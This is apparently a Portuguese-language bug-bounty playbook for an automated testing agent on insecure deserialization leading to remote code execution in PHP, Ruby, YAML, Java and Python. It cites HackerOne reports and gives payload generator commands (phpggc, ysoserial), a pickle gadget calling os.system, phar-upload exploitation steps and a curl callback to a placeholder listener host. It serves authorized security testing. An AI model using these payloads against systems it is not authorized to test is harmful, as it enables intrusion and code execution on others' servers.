---
title: RCE — Desserialização insegura
tags: [rce, deserialization, php, unserialize, phar, marshal, ruby, java, pickle, yaml, gadget]
upstream: hexbrainai.com (HackerOne #141956 Pornhub, #210741 Rockstar, #403083 WooCommerce, #1679624 GitLab, #2438265 RDoc, #396954 Rootstock)
---

# RCE — desserialização insegura

> Desserializar dados do usuário é executar código do atacante. A prova é a
> **execução de um comando** via gadget chain — não basta o objeto "carregar".
> O vetor pode estar escondido: cookie, parâmetro base64, `phar://`, cache, YAML.

## Quando usar

- Você vê dados serializados: `O:8:"stdClass"`, `a:2:{...}`, base64 longo em
  cookie/param, `Marshal`, `__PHP_Incomplete_Class`, YAML com `!!`.
- Upload processado com `phar://`, ou qualquer `fopen`/`file_exists` sobre input.
- Caches/config lidos de arquivo controlável (`.rdoc_options`, doc cache).
- Frameworks: PHP (`unserialize`), Ruby (`Marshal.load`), Java (`readObject`),
  Python (`pickle`/`yaml.load`), .NET (`BinaryFormatter`).

## 1. PHP: `unserialize` e cookie

Pornhub #141956: objeto PHP no **cookie** levava a shell/command execution.
Rockstar #210741: `unserialize` invocava função PHP arbitrária.

Sinal: cookie/param com `O:...:{...}` ou base64 que decodifica para isso.

```bash
echo 'TzoxMjoi...' | base64 -d      # revela O:... objeto
```

Gere o payload com gadget chain conhecida do framework (phpggc):

```bash
phpggc Laravel/RCE1 system id -b   # base64 pronto
```

## 2. PHP: desserialização via `phar://` (sem `unserialize`)

WooCommerce #403083: upload de `poc.jpg` (um PHAR válido, extensão irrelevante) +
`phar://` no `file` do CSV importer → o `fopen` dispara o **metadata deserialize**
do PHAR → RCE. O gatilho é qualquer operação de arquivo sobre `phar://`.

Passos:

1. Suba o PHAR disfarçado de `.jpg` pelo uploader de mídia.
2. Inicie o import e troque o parâmetro `file` para
   `phar:///caminho/poc.jpg`.
3. O `fopen` deserializa o stub → executa o gadget.

Regra: **todo** `fopen`/`file_exists`/`is_file` sobre input pode ser um gatilho
PHAR.

## 3. Ruby: `Marshal.load`

GitLab #1679624 (GitHub import): o importador pegava um campo do JSON do GitHub,
fazia `to_s` e passava para um cache Redis que **`Marshal.load`**. Com um
servidor GitHub falso controlando a resposta, o atacante entregava um objeto
Ruby serializado → gadget chain universal → RCE.

Padrão: import de repositório/backup que serializa objeto em cache (Redis/
Memcached) e desserializa sem validação.

## 4. YAML / config: `yaml.load` com objeto

RDoc #2438265 (CVE-2024-27281): `.rdoc_options` era parseado como **YAML** sem
restringir classes → object injection → RCE. Idem doc cache.

Sinal: qualquer config parseada como YAML/JSON com tipos (`!!ruby/object`,
`!!python/object`) que aceite classes arbitrárias.

## 5. Java: `readObject` / JNDI

Java deserialization (RMI/JMX/HTTP body) com gadget chain (ysoserial). Log4Shell
é um caso especial (ver `rce-jndi-e-log4shell`). JMX RMI command injection
(Mail.ru #703910) e MobileIron (#983548) caem aqui.

```bash
java -jar ysoserial.jar CommonsCollections5 'id' > payload.bin
```

## 6. Python: `pickle` e `yaml.load`

```python
# pickle: __reduce__ executa no load
class E:
    def __reduce__(self): return (os.system, ('id',))
```

Sinal: endpoint que aceita `pickle`/`joblib`/`torch.load` ou `yaml.load` (não
`safe_load`) com input do usuário.

## 7. Confirmação

O gadget chain só conta se o **comando rodar**. Use `id`/OOB:

```
...gadget... system('id') ...
...gadget... system('curl https://LISTENER/rce93471') ...
```

## Evidência mínima (`record_finding`)

- `vector`: onde o dado serializado entra (cookie/param/phar/cache/import).
- `evidence`: o payload (ou gerador, ex. `phpggc ...`) + saída de `id`/callback.
- `control_evidence`: o mesmo vetor com objeto **benigno** (não executa).
- `chain`: biblioteca/gadget usado e versão.

## Cobertura (`record_coverage`)

- `formato` — PHP/Ruby/Java/Python/YAML?
- `vetor` — cookie/param/phar/import/cache?
- `gadget` — qual chain executou?
- `rce` — `id`/OOB confirmado?
- `contexto` — usuário/host.

## Falsos positivos e kill signals

- Objeto "carrega" mas nenhum comando executa (sem gadget na versão).
- `unserialize` só aceita classes em **allowlist** (PHP 7+ `allowed_classes`).
- `phar://` bloqueado/`phar.readonly`/wrapper desabilitado.
- `yaml.safe_load`/`JSON.parse` (sem tipos) → sem object injection.
- Erro de parse (`unserialize(): Error at offset`) sem efeito → payload inválido.

## Orçamento e parada

- Identifique o formato/versão antes de montar a chain; chain errada só gera erro.
- Prove com `id`; não use reverse shell.
- Se houver allowlist/sandbox, registre `protegido` e procure outro vetor (ex.:
  `phar://` quando `unserialize` está bloqueado).
